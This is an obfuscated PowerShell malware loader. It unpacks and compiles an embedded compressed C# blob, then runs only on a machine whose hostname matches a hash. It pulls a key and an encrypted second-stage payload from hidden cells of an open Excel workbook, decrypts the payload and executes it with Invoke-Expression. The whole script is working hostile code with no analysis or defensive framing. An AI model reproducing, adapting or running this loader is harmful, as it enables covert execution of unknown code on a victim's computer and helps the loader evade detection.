$TRoeCRb  = "H4sIAGcE9GkC/9VWbU/aUBT+3l9x4gfTCmsAAVkQEygg8yWioGExurTlaoul7fqCMOW/79wXsC2YuWXJsibQ3t7nPuc5bxykOLTdRxgswohM61JypQ6IGQd2tFC1YOFH3mOg+9YigxmSeVSXJD82HNsE09HDEEYnJw+XVqF3/hVeJMDLD+yZHhEIIz1ClLGIyO0dHF9eGNaxHEYB5fPx5LMXjBVxhl7ckjzoNUuVKoSWDg3gC5REkFFWlDWYXgGJ4sClSFXzpn4ckZ4eWnLHNb0xUqnXw25NPSZRCxWE8tqkUmcsS4mr5b4IsULexeRsaHdWYm0XuZNKhUsGCnzHGD9Sf/PNdiN4Qnxh3u40291CoR1ndmdsV2t2O61Op5vYnekBhNSWS55hwCS1YtsZk0BOWHjwApApj0156ng7BEM9I+5jZNFVrgHlpA9ru4bDdCUMpugmnG6CdGXY3cWXkIOJkmKf5HLpzLAgIe9rA2RqRDFu2bE7ODwEeQJ7UFPS9ij6vgGzzbco/GnzLaqS6R35ikUFXvnq6AhKxQzzjH416KH0+9BQm75P3DE9qQ49Hll5Z1TbURIUSylbbsYbOFNK6cJn0f0WEjJmIXyvN+DKC2oyezLyQM+4mKeVNbahyLJBfXO5oyyINfiEa1QqFG5ndj7CjHQrZjSSYn6/Rc7C0Vy/TLVInrtMPU5W2ioE9Pa7VR27pkXMJzz/ki1PopsWyKaFPCba3+zSZLeyXmWB5m6bedjP1AmD0hoUgeGyd7Enu914K7YhApyHypb9RH0lq6uUqq5sjPh9D41WtcJB7XO1EmPfFObF0n65Uj2oZbp0+Udlui2dfVsvPV/1r72yPfpIUhOJEaLvRYYTUv5Jjp1Ejit/JccBy/H+/5tjMa961z++n89vtH48P1nl2NBDUi1rtm+RIMLpnodfT+gmCUHHTwPw6W02Z9KCCPWULID//Irxv2atb2C/3IDA0mphkovVu03cuTcmHMdV07WqtbRNZF8f09GMSPHEoP1TbXCQGSg8Pibjo8SeO8NwqN3Am7ZYgESQs9HKuCHSoq+j0iYm+zOF9a4OA90NsaanXdvVnZbjmU8yt5iHQl4YFyN1Y/4spaX0E7V3qju9CQAA"
$KXzW   = [System.IO.MemoryStream][Convert]::FromBase64String($TRoeCRb)
$YRGk7   = [System.IO.Compression.GzipStream]::new($KXzW, [System.IO.Compression.CompressionMode]::Decompress)
$UbZCaR   = [System.IO.StreamReader]::new($YRGk7)
$O5SOb = $UbZCaR.ReadToEnd()
Add-Type -TypeDefinition $O5SOb

$expectedHash = "A045A54E5737EF"
$hostname     = $env:COMPUTERNAME

if (([XJJfQh0HMY]::LsXxaQ($hostname, [uint32]3735928559) -ne $expectedHash) -and ($hostname.Length -ne 7)) { exit }
$xl   = [Runtime.InteropServices.Marshal]::GetActiveObject("Excel.Application")
$ws   = $xl.Workbooks.Item(1).Sheets.Item("Data")
$key  = $ws.Cells.Item(1048572, 16384).Value2

if ([XJJfQh0HMY]::Pia2wRPUo4iX($hostname, [uint32]3405691582) -ne $key) { exit }

$enc2 = $ws.Cells.Item(1048573, 16384).Value2

$payload2 = [System.Text.Encoding]::UTF8.GetString([XJJfQh0HMY]::HUzqMxVCPuxJ($enc2, $key))
Invoke-Expression $payload2
